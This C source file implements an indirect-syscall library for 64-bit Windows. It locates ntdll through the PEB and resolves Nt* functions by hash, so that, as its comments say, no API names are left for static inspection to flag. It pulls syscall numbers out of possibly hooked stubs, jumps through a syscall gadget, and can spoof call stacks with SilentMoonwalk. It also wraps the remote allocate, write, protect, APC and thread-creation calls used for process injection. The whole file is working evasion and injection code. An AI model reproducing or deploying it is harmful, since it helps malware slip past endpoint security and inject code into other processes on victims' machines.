/*
 * ntsys implementation - see ntsys.h. x64 only; other architectures get an
 * empty translation unit so shared build scripts stay simple.
 */

#ifdef _WIN64

#include "ntsys.h"

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#if defined(NTSYS_SMW)
#include "smw/smw.h"
#endif

typedef struct {
  unsigned short Length;
  unsigned short MaximumLength;
  wchar_t *Buffer;
} ntsys_unicode_string;

uintptr_t ntsys_module_base(const wchar_t *module) {
  uintptr_t peb = __readgsqword(0x60);
  uintptr_t ldr = *(uintptr_t *)(peb + 0x18);
  uintptr_t head = ldr + 0x20; /* InMemoryOrderModuleList */
  uintptr_t cur = *(uintptr_t *)head;

  while (cur != 0 && cur != head) {
    uintptr_t dllbase = *(uintptr_t *)(cur + 0x20);
    ntsys_unicode_string *name = (ntsys_unicode_string *)(cur + 0x48);
    if (dllbase != 0 && name->Buffer != NULL) {
      unsigned int len = name->Length / sizeof(wchar_t);
      unsigned int want = 0;
      unsigned int i;
      while (module[want] != L'\0') {
        want++;
      }
      if (len == want) {
        for (i = 0; i < len; i++) {
          wchar_t c = name->Buffer[i];
          if (c >= L'A' && c <= L'Z') {
            c += 32;
          }
          if (c != module[i]) {
            break;
          }
        }
        if (i == len) {
          return dllbase;
        }
      }
    }
    cur = *(uintptr_t *)cur;
  }
  return 0;
}

static int ntsys_export_tables(uintptr_t base, IMAGE_EXPORT_DIRECTORY **out_dir,
                               uint32_t **names, uint32_t **funcs,
                               uint16_t **ords) {
  IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)base;
  IMAGE_NT_HEADERS *nt;
  IMAGE_DATA_DIRECTORY *exp_dir;
  IMAGE_EXPORT_DIRECTORY *dir;
  uint32_t image_size;

  if (base == 0 || dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0) {
    return 0;
  }
  nt = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
  if (nt->Signature != IMAGE_NT_SIGNATURE) {
    return 0;
  }
  image_size = nt->OptionalHeader.SizeOfImage;
  exp_dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
  if (exp_dir->VirtualAddress == 0 ||
      exp_dir->Size < sizeof(IMAGE_EXPORT_DIRECTORY) ||
      exp_dir->VirtualAddress >= image_size ||
      image_size - exp_dir->VirtualAddress < sizeof(IMAGE_EXPORT_DIRECTORY)) {
    return 0;
  }
  dir = (IMAGE_EXPORT_DIRECTORY *)(base + exp_dir->VirtualAddress);
  if (dir->NumberOfNames == 0 || dir->NumberOfFunctions == 0 ||
      dir->AddressOfNames == 0 || dir->AddressOfFunctions == 0 ||
      dir->AddressOfNameOrdinals == 0) {
    return 0;
  }
  *out_dir = dir;
  *names = (uint32_t *)(base + dir->AddressOfNames);
  *funcs = (uint32_t *)(base + dir->AddressOfFunctions);
  *ords = (uint16_t *)(base + dir->AddressOfNameOrdinals);
  return 1;
}

uintptr_t ntsys_export(uintptr_t base, const char *name) {
  IMAGE_EXPORT_DIRECTORY *dir;
  uint32_t *names, *funcs;
  uint16_t *ords;
  uint32_t i;

  if (!ntsys_export_tables(base, &dir, &names, &funcs, &ords)) {
    return 0;
  }
  for (i = 0; i < dir->NumberOfNames; i++) {
    char *cname;
    if (ords[i] >= dir->NumberOfFunctions) {
      continue;
    }
    cname = (char *)(base + names[i]);
    if (strcmp(cname, name) == 0) {
      return base + funcs[ords[i]];
    }
  }
  return 0;
}

/*
 * SSN resolution. Exports are located by FNV-1a name hash so the loader keeps
 * no plaintext Nt* API names that static inspection can strip or flag. The
 * preferred method reads the number straight out of the Nt* stub:
 *
 *   4C 8B D1          mov r10, rcx
 *   B8 xx xx xx xx    mov eax, SSN
 *   ...               optional hooks (e.g. test/jne on Windows 10)
 *   0F 05             syscall
 *   C3                ret
 *
 * If the stub is hooked and cannot be parsed, rank the export address among
 * all Zw* exports by address. Windows lays the stubs out in SSN order; a
 * wrong SSN makes the kernel run an unrelated service with the caller's
 * arguments, so an unranked address is rejected rather than guessed.
 */
static struct {
  unsigned int hash;
  unsigned int ssn;
} ntsys_ssn_cache[16];
static int ntsys_ssn_cache_n = 0;

static unsigned int ntsys_hash_ascii(const char *name) {
  unsigned int h = 2166136261u;
  while (*name != '\0') {
    h ^= (unsigned char)*name++;
    h *= 16777619u;
  }
  return h;
}

static uintptr_t ntsys_export_hash(uintptr_t base, unsigned int hash) {
  IMAGE_EXPORT_DIRECTORY *dir;
  uint32_t *names, *funcs;
  uint16_t *ords;
  uint32_t i;

  if (!ntsys_export_tables(base, &dir, &names, &funcs, &ords)) {
    return 0;
  }
  for (i = 0; i < dir->NumberOfNames; i++) {
    char *cname;
    if (ords[i] >= dir->NumberOfFunctions) {
      continue;
    }
    cname = (char *)(base + names[i]);
    if (ntsys_hash_ascii(cname) == hash) {
      return base + funcs[ords[i]];
    }
  }
  return 0;
}

static unsigned int ntsys_ssn_from_stub(uintptr_t ntdll, uintptr_t addr) {
  const unsigned char *p = (const unsigned char *)addr;
  IMAGE_DOS_HEADER *dos;
  IMAGE_NT_HEADERS *nt;
  size_t image_size, off_in_img;
  int off, sys;

  if (ntdll == 0 || addr == 0 || addr < ntdll) {
    return NTSYS_SSN_INVALID;
  }
  dos = (IMAGE_DOS_HEADER *)ntdll;
  if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0) {
    return NTSYS_SSN_INVALID;
  }
  nt = (IMAGE_NT_HEADERS *)(ntdll + dos->e_lfanew);
  if (nt->Signature != IMAGE_NT_SIGNATURE) {
    return NTSYS_SSN_INVALID;
  }
  image_size = (size_t)nt->OptionalHeader.SizeOfImage;
  off_in_img = (size_t)(addr - ntdll);
  if (off_in_img >= image_size || image_size - off_in_img < 40) {
    return NTSYS_SSN_INVALID;
  }
  /* Tolerate a short hotpatch prefix before the standard stub. */
  for (off = 0; off <= 12; off++) {
    if (p[off] == 0x4C && p[off + 1] == 0x8B && p[off + 2] == 0xD1 &&
        p[off + 3] == 0xB8) {
      for (sys = off + 8; sys <= off + 24; sys++) {
        if (p[sys] == 0x0F && p[sys + 1] == 0x05 && p[sys + 2] == 0xC3) {
          return (unsigned int)p[off + 4] | ((unsigned int)p[off + 5] << 8) |
                 ((unsigned int)p[off + 6] << 16) |
                 ((unsigned int)p[off + 7] << 24);
        }
      }
      return NTSYS_SSN_INVALID;
    }
  }
  return NTSYS_SSN_INVALID;
}

static unsigned int ntsys_ssn_cache_get(unsigned int hash) {
  int i;

  for (i = 0; i < ntsys_ssn_cache_n; i++) {
    if (ntsys_ssn_cache[i].hash == hash) {
      return ntsys_ssn_cache[i].ssn;
    }
  }
  return NTSYS_SSN_INVALID;
}

static void ntsys_ssn_cache_put(unsigned int hash, unsigned int ssn) {
  if (ntsys_ssn_cache_n <
      (int)(sizeof(ntsys_ssn_cache) / sizeof(ntsys_ssn_cache[0]))) {
    ntsys_ssn_cache[ntsys_ssn_cache_n].hash = hash;
    ntsys_ssn_cache[ntsys_ssn_cache_n].ssn = ssn;
    ntsys_ssn_cache_n++;
  }
}

/* Count the Zw* exports whose stub address is below the target Nt* export.
 * Nt* and Zw* twins share an address, so that count is the SSN without
 * needing the plaintext twin name or sorting a table. */
static unsigned int ntsys_ssn_by_rank(uintptr_t ntdll, uintptr_t target) {
  IMAGE_EXPORT_DIRECTORY *dir;
  uint32_t *names, *funcs;
  uint16_t *ords;
  uint32_t k;
  unsigned int rank = 0;
  int found = 0;

  if (!ntsys_export_tables(ntdll, &dir, &names, &funcs, &ords)) {
    return NTSYS_SSN_INVALID;
  }
  for (k = 0; k < dir->NumberOfNames; k++) {
    char *cname;
    uintptr_t addr;
    if (ords[k] >= dir->NumberOfFunctions) {
      continue;
    }
    cname = (char *)(ntdll + names[k]);
    if (cname[0] != 'Z' || cname[1] != 'w' || cname[2] == '\0') {
      continue;
    }
    addr = ntdll + funcs[ords[k]];
    if (addr == target) {
      found = 1;
    } else if (addr < target) {
      rank++;
    }
  }
  return found ? rank : NTSYS_SSN_INVALID;
}

unsigned int ntsys_ssn_hash(unsigned int name_hash) {
  uintptr_t ntdll, nt_addr;
  unsigned int ssn;

  ssn = ntsys_ssn_cache_get(name_hash);
  if (ssn != NTSYS_SSN_INVALID) {
    return ssn;
  }

  ntdll = ntsys_module_base(L"ntdll.dll");
  if (ntdll == 0) {
    return NTSYS_SSN_INVALID;
  }

  nt_addr = ntsys_export_hash(ntdll, name_hash);
  if (nt_addr == 0) {
    return NTSYS_SSN_INVALID;
  }
  ssn = ntsys_ssn_from_stub(ntdll, nt_addr);
  if (ssn == NTSYS_SSN_INVALID) {
    ssn = ntsys_ssn_by_rank(ntdll, nt_addr);
  }
  if (ssn != NTSYS_SSN_INVALID) {
    ntsys_ssn_cache_put(name_hash, ssn);
  }
  return ssn;
}

uintptr_t ntsys_gadget(void) {
  static uintptr_t gadget = 0;
  static int searched = 0;
  IMAGE_DOS_HEADER *dos;
  IMAGE_NT_HEADERS *nt;
  IMAGE_SECTION_HEADER *sec;
  uint32_t i;
  unsigned char *p;
  size_t k, size;
  SIZE_T image_size;
  uintptr_t ntdll;

  if (searched) {
    return gadget;
  }
  searched = 1;
  ntdll = ntsys_module_base(L"ntdll.dll");
  if (ntdll == 0) {
    return 0;
  }
  dos = (IMAGE_DOS_HEADER *)ntdll;
  if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0) {
    return 0;
  }
  nt = (IMAGE_NT_HEADERS *)(ntdll + dos->e_lfanew);
  if (nt->Signature != IMAGE_NT_SIGNATURE) {
    return 0;
  }
  sec = IMAGE_FIRST_SECTION(nt);
  image_size = nt->OptionalHeader.SizeOfImage;
  for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
    SIZE_T va = sec[i].VirtualAddress;

    if ((sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) == 0) {
      continue;
    }
    /* Bound the scan by the mapped size, not the file size: SizeOfRawData
     * can exceed VirtualSize and reading past the image would fault. */
    if (va >= image_size) {
      continue;
    }
    size = sec[i].Misc.VirtualSize;
    if (size < 4) {
      continue;
    }
    if (size > image_size - va) {
      size = image_size - va;
    }
    p = (unsigned char *)(ntdll + va);
    for (k = 0; k + 2 < size; k++) {
      if (p[k] == 0x0F && p[k + 1] == 0x05 && p[k + 2] == 0xC3) {
        gadget = (uintptr_t)(p + k);
        return gadget;
      }
    }
  }
  return 0;
}

int ntsys_ready(void) { return ntsys_gadget() != 0; }

long ntsys_invoke(unsigned int ssn, uintptr_t gadget,
                  const unsigned long long *args /* [11] */, int argc) {
  long ret;
  if (ssn == NTSYS_SSN_INVALID || gadget == 0) {
    return (long)0xC0000001L; /* STATUS_UNSUCCESSFUL */
  }
#if defined(NTSYS_SMW)
  /*
   * SilentMoonwalk spoofs the call stack by synthesizing unwind frames with
   * its own assembly stub, which has an 8-argument ceiling. Route every
   * narrower syscall through it; wider ones (NtCreateThreadEx) keep the
   * plain indirect path. smw_ensure_init() is checked first because
   * spoof_call() also returns 0 on a failed init, which would otherwise be
   * mistaken for a successful NTSTATUS.
   */
  if (argc <= 8 && smw_ensure_init()) {
    FUNCTION_CALL call;
    int i;

    memset(&call, 0, sizeof(call));
    call.ptr = (PVOID)gadget;
    call.ssn = ssn;
    call.argc = argc;
    for (i = 0; i < argc; i++) {
      call.args[i] = (ULONG_PTR)args[i];
    }
    return (long)spoof_call(&call);
  }
#endif
  (void)argc; /* only meaningful to the SilentMoonwalk branch above */
  /* Frame math: the prologue pushes rdi/rsi/rbx (24 bytes), then we reserve
   * 0x58 = 24 (saved regs) + 8 (ret addr handled by call) ... the 7 stack
   * slots live at 0x20..0x50 and must stay strictly below the pushed regs;
   * 0x48 here silently corrupts saved rbx/rsi and crashes the caller. */
  __asm__ volatile("subq $0x58, %%rsp\n\t"
                   "movq 32(%3), %%rax\n\t"
                   "movq %%rax, 0x20(%%rsp)\n\t"
                   "movq 40(%3), %%rax\n\t"
                   "movq %%rax, 0x28(%%rsp)\n\t"
                   "movq 48(%3), %%rax\n\t"
                   "movq %%rax, 0x30(%%rsp)\n\t"
                   "movq 56(%3), %%rax\n\t"
                   "movq %%rax, 0x38(%%rsp)\n\t"
                   "movq 64(%3), %%rax\n\t"
                   "movq %%rax, 0x40(%%rsp)\n\t"
                   "movq 72(%3), %%rax\n\t"
                   "movq %%rax, 0x48(%%rsp)\n\t"
                   "movq 80(%3), %%rax\n\t"
                   "movq %%rax, 0x50(%%rsp)\n\t"
                   "movq 0(%3), %%r10\n\t"
                   "movq 8(%3), %%rdx\n\t"
                   "movq 16(%3), %%r8\n\t"
                   "movq 24(%3), %%r9\n\t"
                   "movl %k2, %%eax\n\t"
                   "movq %1, %%r11\n\t"
                   "call *%%r11\n\t"
                   "addq $0x58, %%rsp\n\t"
                   : "=&a"(ret)
                   : "r"(gadget), "r"((unsigned long long)ssn), "r"(args)
                   : "r10", "r11", "rdx", "r8", "r9", "rcx", "memory", "cc");
  return ret;
}

#define NTSYS_HASH_ALLOCATE_VIRTUAL_MEMORY 0xCA67B978u
#define NTSYS_HASH_WRITE_VIRTUAL_MEMORY 0x43E32F32u
#define NTSYS_HASH_PROTECT_VIRTUAL_MEMORY 0xBD799926u
#define NTSYS_HASH_QUEUE_APC_THREAD 0xB10F026Cu
#define NTSYS_HASH_CREATE_THREAD_EX 0xED0594DAu

BOOL ntsys_alloc_rw(HANDLE proc, void **base, SIZE_T *size) {
  unsigned long long args[11] = {0};
  void *baddr = *base;
  SIZE_T rsize = *size;
  long st;

  args[0] = (unsigned long long)proc;
  args[1] = (unsigned long long)&baddr; /* in/out: base address */
  args[3] = (unsigned long long)&rsize; /* in/out: region size */
  args[4] = MEM_COMMIT | MEM_RESERVE;
  args[5] = PAGE_READWRITE;
  st = ntsys_invoke(ntsys_ssn_hash(NTSYS_HASH_ALLOCATE_VIRTUAL_MEMORY),
                    ntsys_gadget(), args, 6);
  if (st < 0) {
    return FALSE;
  }
  *base = baddr; /* NT rounds the base down to a page boundary */
  *size = rsize;
  return TRUE;
}

BOOL ntsys_write_mem(HANDLE proc, void *base, const void *buf, SIZE_T len) {
  unsigned long long args[11] = {0};
  SIZE_T written = 0;

  args[0] = (unsigned long long)proc;
  args[1] = (unsigned long long)base;
  args[2] = (unsigned long long)buf;
  args[3] = (unsigned long long)len;
  args[4] = (unsigned long long)&written;
  return ntsys_invoke(ntsys_ssn_hash(NTSYS_HASH_WRITE_VIRTUAL_MEMORY),
                      ntsys_gadget(), args, 5) >= 0;
}

BOOL ntsys_protect_rx(HANDLE proc, void **base, SIZE_T *size) {
  unsigned long long args[11] = {0};
  DWORD old = 0;
  void *baddr = *base;
  SIZE_T rsize = *size;
  long st;

  args[0] = (unsigned long long)proc;
  args[1] = (unsigned long long)&baddr;
  args[2] = (unsigned long long)&rsize;
  args[3] = PAGE_EXECUTE_READ;
  args[4] = (unsigned long long)&old;
  st = ntsys_invoke(ntsys_ssn_hash(NTSYS_HASH_PROTECT_VIRTUAL_MEMORY),
                    ntsys_gadget(), args, 5);
  if (st < 0) {
    return FALSE;
  }
  *base = baddr; /* NT rounds the base down to a page boundary */
  *size = rsize;
  return TRUE;
}

BOOL ntsys_queue_apc(HANDLE thread, void *routine) {
  unsigned long long args[11] = {0};

  args[0] = (unsigned long long)thread;
  args[1] =
      (unsigned long long)routine; /* normal routine: void (*)(ULONG_PTR) */
  return ntsys_invoke(ntsys_ssn_hash(NTSYS_HASH_QUEUE_APC_THREAD),
                      ntsys_gadget(), args, 5) >= 0;
}

BOOL ntsys_create_remote_thread(HANDLE proc, void *routine, HANDLE *out) {
  unsigned long long args[11] = {0};
  HANDLE h = NULL;
  long st;

  args[0] = (unsigned long long)&h;
  args[1] = 0x1FFFFF; /* THREAD_ALL_ACCESS */
  args[3] = (unsigned long long)proc;
  args[4] = (unsigned long long)routine;
  args[6] = 0; /* run immediately, not suspended */
  st = ntsys_invoke(ntsys_ssn_hash(NTSYS_HASH_CREATE_THREAD_EX), ntsys_gadget(),
                    args, 11);
  if (st < 0 || h == NULL) {
    return FALSE;
  }
  *out = h;
  return TRUE;
}

#else /* !_WIN64: keep the translation unit non-empty */

typedef int ntsys_placeholder_t;

#endif /* _WIN64 */
